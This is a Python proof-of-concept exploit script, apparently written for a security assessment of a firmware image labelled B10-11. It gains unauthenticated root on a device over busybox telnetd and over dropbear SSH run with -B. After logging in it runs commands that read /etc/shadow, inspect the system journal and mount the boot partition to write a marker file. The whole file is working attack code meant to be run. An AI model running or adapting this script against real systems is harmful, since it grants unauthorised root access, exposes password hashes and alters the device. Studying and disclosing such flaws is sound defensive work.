#!/usr/bin/env python3
"""login_poc.py — B10-11 PoC driver: unauthenticated root over the vendor telnetd (23) and dropbear (22).

Python standard library only (no paramiko/pexpect on the server).

  * telnet : raw TCP client -> busybox telnetd -> /bin/login (PAM) -> type "root", send NO password.
  * ssh    : the host's OpenSSH client under a pty -> dropbear (systemd socket activation, "-B"). dropbear with
             -B and a blank password accepts the client's initial "none" authentication request, so the client
             never prompts ("Authenticated to ... using \"none\""). If a password prompt did appear, the script
             answers it with an empty line and that is recorded.

usage: login_poc.py --telnet-port 23312 --ssh-port 22312 --out-dir DIR [--host 127.0.0.1] [--ssh /usr/bin/ssh]

Writes into --out-dir:
  telnet_session.txt   cleaned transcript of the telnet login + commands (what was sent is marked)
  ssh_session.txt      raw pty transcript of the OpenSSH client (ssh -v)
  ssh_keepalive.txt    transcript of the 2nd SSH session kept alive to show the live dropbear "-B" process
  result.json          per-step result + timings
"""
import argparse
import json
import os
import pty
import re
import select
import socket
import sys
import threading
import time

TELNET_CMDS = [
    ("whoami", "whoami"),
    ("id", "id"),
    ("uname", "uname -a"),
    ("remote", "who am i 2>/dev/null || who"),
    ("shadow", "head -n 1 /etc/shadow"),
    ("dropbear_default", "cat /etc/default/dropbear"),
    ("enabled", "systemctl is-enabled dropbear.socket telnetd.service 2>&1"),
    ("listeners", "netstat -ltn 2>/dev/null | grep -E ':(22|23)\\s'"),
    ("dropbear_procs", "ps -ef 2>/dev/null | grep '[d]ropbear' || ps | grep '[d]ropbear'"),
    ("journal_boot", "journalctl -b --no-pager -o short 2>/dev/null | grep -E 'dropbearkey|dropbear.socket|Started Telnet|telnetd' | head -n 6"),
    ("journal_dropbear", "journalctl -b --no-pager -o short 2>/dev/null | grep -i 'dropbear\\[' | tail -n 6"),
    ("journal_login", "journalctl -b --no-pager -o short 2>/dev/null | grep -iE 'login\\[' | tail -n 5"),
    ("boot_write", "mkdir -p /mnt && mount /dev/vda1 /mnt && echo 'B10-11 PoC: unauthenticated root wrote this file' > /mnt/B10-11-POC.TXT && ls -la /mnt && umount /mnt"),
]
# steps that must run while the keep-alive SSH session is logged in
DURING_KEEPALIVE = {"dropbear_procs"}


def now():
    return time.strftime("%H:%M:%S")


class TelnetClient:
    def __init__(self, host, port, raw_log):
        self.s = socket.create_connection((host, port), timeout=15)
        self.s.settimeout(1.0)
        self.raw = b""
        self.raw_log = open(raw_log, "wb")

    def pump(self, t=0.5):
        r, _, _ = select.select([self.s], [], [], t)
        if r:
            d = self.s.recv(8192)
            if not d:
                raise EOFError("telnet connection closed by peer")
            self.raw += d
            self.raw_log.write(d)
            self.raw_log.flush()

    def clean(self):
        out = bytearray()
        data = self.raw
        i = 0
        while i < len(data):
            if data[i] == 0xFF and i + 1 < len(data):
                c = data[i + 1]
                if c in (0xFB, 0xFC, 0xFD, 0xFE):
                    i += 3
                    continue
                if c == 0xFF:
                    out.append(0xFF)
                    i += 2
                    continue
                if c == 0xFA:  # SB ... IAC SE
                    j = data.find(b"\xff\xf0", i)
                    i = (j + 2) if j >= 0 else len(data)
                    continue
                i += 2
                continue
            out.append(data[i])
            i += 1
        return out.decode("utf-8", "replace").replace("\r\r\n", "\n").replace("\r\n", "\n").replace("\r", "")

    def wait(self, pattern, timeout):
        rx = re.compile(pattern, re.M)
        end = time.time() + timeout
        while time.time() < end:
            m = rx.search(self.clean())
            if m:
                return m
            self.pump(0.5)
        raise TimeoutError("timeout (%ds) waiting for /%s/" % (timeout, pattern))

    def send(self, text):
        self.raw_log.write(("\n[PoC %s SENT] %r\n" % (now(), text)).encode())
        self.raw_log.flush()
        self.s.sendall(text.encode())


def run_cmd(tc, cmd, timeout):
    """Run one command in the telnet shell; return (exit_code, output) using an end marker."""
    tag = "EOC%d" % int(time.time() * 1000 % 100000)
    start = len(tc.clean())
    tc.send(cmd + "; echo " + tag + "$?\r")
    m = tc.wait(r"^" + tag + r"(\d+)", timeout)      # marker line printed by the shell (echo TAG$?)
    text = tc.clean()[start:]
    # output = everything after the echoed command line (which may wrap), up to the marker line
    lines = text.split("\n")
    first = next(i for i, ln in enumerate(lines) if ("echo " + tag + "$?") in ln)
    body = []
    for ln in lines[first + 1:]:
        if ln.startswith(tag):
            break
        body.append(ln)
    return int(m.group(1)), "\n".join(body)


def ssh_pty_session(argv, sends, log_path, timeout):
    """Run argv under a pty; each element of `sends` is (bytes regex to wait for, bytes to send)."""
    pid, fd = pty.fork()
    if pid == 0:
        os.execvp(argv[0], argv)
        os._exit(127)
    log = open(log_path, "wb")
    buf = b""
    step = 0
    end = time.time() + timeout
    status = None
    while time.time() < end:
        r, _, _ = select.select([fd], [], [], 1.0)
        if r:
            try:
                d = os.read(fd, 8192)
            except OSError:
                d = b""
            if not d:
                break
            buf += d
            log.write(d)
            log.flush()
        if step < len(sends) and re.search(sends[step][0], buf):
            time.sleep(0.5)
            os.write(fd, sends[step][1])
            log.write(("\n[PoC %s SENT] %r\n" % (now(), sends[step][1])).encode())
            log.flush()
            step += 1
        w, st = os.waitpid(pid, os.WNOHANG)
        if w == pid:
            status = st
            break
    if status is None:
        try:
            os.close(fd)
        except OSError:
            pass
        try:
            w, status = os.waitpid(pid, 0)
        except ChildProcessError:
            status = -1
    log.close()
    return buf.decode("utf-8", "replace"), status, step


def ssh_facts(txt, status, nsteps):
    return {
        "exit_status": (os.waitstatus_to_exitcode(status) if status is not None and status >= 0 else status),
        "password_prompts_answered": nsteps,
        "authenticated_using_none": bool(re.search(r'Authenticated to .* using "none"', txt)),
        "uid0_in_output": "uid=0(root)" in txt,
    }


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--telnet-port", type=int, required=True)
    ap.add_argument("--ssh-port", type=int, required=True)
    ap.add_argument("--out-dir", required=True)
    ap.add_argument("--ssh", default="/usr/bin/ssh")
    ap.add_argument("--cmd-timeout", type=float, default=120.0)
    a = ap.parse_args()
    os.makedirs(a.out_dir, exist_ok=True)
    res = {"t0": time.strftime("%Y-%m-%d %H:%M:%S"), "host": a.host, "telnet_port": a.telnet_port,
           "ssh_port": a.ssh_port, "steps": [], "outputs": {}}

    def step(name, ok, **kw):
        kw.update(step=name, ok=bool(ok), t=now())
        res["steps"].append(kw)
        print("[%s] %-22s %s %s" % (now(), name, "OK" if ok else "FAIL", kw.get("note", "")), flush=True)

    ssh_opts = ["-v", "-p", str(a.ssh_port), "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
                "-o", "PubkeyAuthentication=no", "-o", "PreferredAuthentications=password",
                "-o", "NumberOfPasswordPrompts=1", "-o", "ConnectTimeout=20", "-o", "LogLevel=DEBUG1"]
    prompt = [(rb"[Pp]assword:", b"\r")]
    keep = {}

    # ---- 1) telnet: connect, log in as root with NO password -------------------------------------------
    t0 = time.time()
    tc = TelnetClient(a.host, a.telnet_port, os.path.join(a.out_dir, "telnet_session.raw"))
    tc.wait(r"login:\s*$", 120)
    res["telnet_banner"] = tc.clean()[:600]
    step("telnet_login_prompt", True, note="busybox telnetd login prompt seen after %.1fs" % (time.time() - t0))
    t_login = time.time()
    tc.send("root\r")                      # no password is ever sent
    tc.wait(r":~# ", 180)                   # root's bash prompt -> login succeeded without any password
    code, out = run_cmd(tc, "whoami", a.cmd_timeout)
    run_cmd(tc, "stty cols 200 rows 50", a.cmd_timeout)  # keep long lines from wrapping in the transcript
    step("telnet_root_login", code == 0 and out.strip() == "root",
         note="sent only 'root<CR>'; whoami -> %r after %.0fs" % (out.strip(), time.time() - t_login))

    # ---- 2) ssh: OpenSSH client, blank password (no prompt expected: dropbear -B accepts "none") -------
    t1 = time.time()
    txt, st, nsteps = ssh_pty_session(
        [a.ssh, *ssh_opts, "root@" + a.host, "id; uname -n; head -n 1 /etc/shadow"],
        prompt, os.path.join(a.out_dir, "ssh_session.txt"), 300)
    facts = ssh_facts(txt, st, nsteps)
    res["ssh_session"] = facts
    step("ssh_blank_password", facts["uid0_in_output"] and facts["exit_status"] == 0,
         note="exit=%s none_auth=%s password_prompts=%d (%.0fs)" % (
             facts["exit_status"], facts["authenticated_using_none"], nsteps, time.time() - t1))

    def keepalive():
        t, s, n = ssh_pty_session([a.ssh, *ssh_opts, "root@" + a.host, "sleep 90; id"],
                                  prompt, os.path.join(a.out_dir, "ssh_keepalive.txt"), 400)
        keep["facts"] = ssh_facts(t, s, n)
    th = threading.Thread(target=keepalive, daemon=True)
    th.start()
    kp = os.path.join(a.out_dir, "ssh_keepalive.txt")
    deadline = time.time() + 200
    while time.time() < deadline:          # wait until the 2nd session is authenticated
        try:
            if re.search(r'Authenticated to .* using "none"|\[PoC .* SENT\]', open(kp, encoding="utf-8", errors="replace").read()):
                break
        except OSError:
            pass
        time.sleep(1)
    time.sleep(15)

    # ---- 3) run the remaining commands from the telnet root shell -------------------------------------
    for name, cmd in TELNET_CMDS:
        if name == "whoami" or (name not in DURING_KEEPALIVE and name in res["outputs"]):
            continue
        code, out = run_cmd(tc, cmd, a.cmd_timeout)
        res["outputs"][name] = {"cmd": cmd, "rc": code, "out": out}
        print("    %s $ %s\n%s" % (name, cmd, out), flush=True)
        if name == "dropbear_procs":
            step("live_dropbear_B_flag", " -B" in out, note="per-connection dropbear process line contains -B")
        if name == "journal_dropbear":
            step("dropbear_blank_pw_log", "blank password" in out.lower(), note="journal: blank-password SSH auth for root")
        if name == "journal_login":
            step("login_blank_pw_log", "blank password" in out.lower() and "ROOT LOGIN" in out, note="journal: PAM blank-password root telnet login")
        if name == "boot_write":
            step("boot_partition_write", code == 0 and "B10-11-POC.TXT" in out, note="marker file created on /dev/vda1 (FAT boot partition)")
    tc.send("exit\r")
    th.join(timeout=300)
    res["ssh_keepalive"] = keep.get("facts")
    res["failed"] = not all(s["ok"] for s in res["steps"])
    tc.raw_log.close()
    try:
        tc.s.close()
    except OSError:
        pass
    raw = open(os.path.join(a.out_dir, "telnet_session.raw"), "rb").read()
    text = raw.decode("utf-8", "replace")
    text = re.sub(r"\xff[\xfb\xfc\xfd\xfe].", "", text)
    text = text.replace("\r\r\n", "\n").replace("\r\n", "\n").replace("\r", "")
    open(os.path.join(a.out_dir, "telnet_session.txt"), "w", encoding="utf-8").write(text)
    os.remove(os.path.join(a.out_dir, "telnet_session.raw"))
    json.dump(res, open(os.path.join(a.out_dir, "result.json"), "w"), indent=1)
    print("result:", "FAILED" if res["failed"] else "ALL STEPS OK", "->", a.out_dir)
    return 1 if res["failed"] else 0


if __name__ == "__main__":
    sys.exit(main())
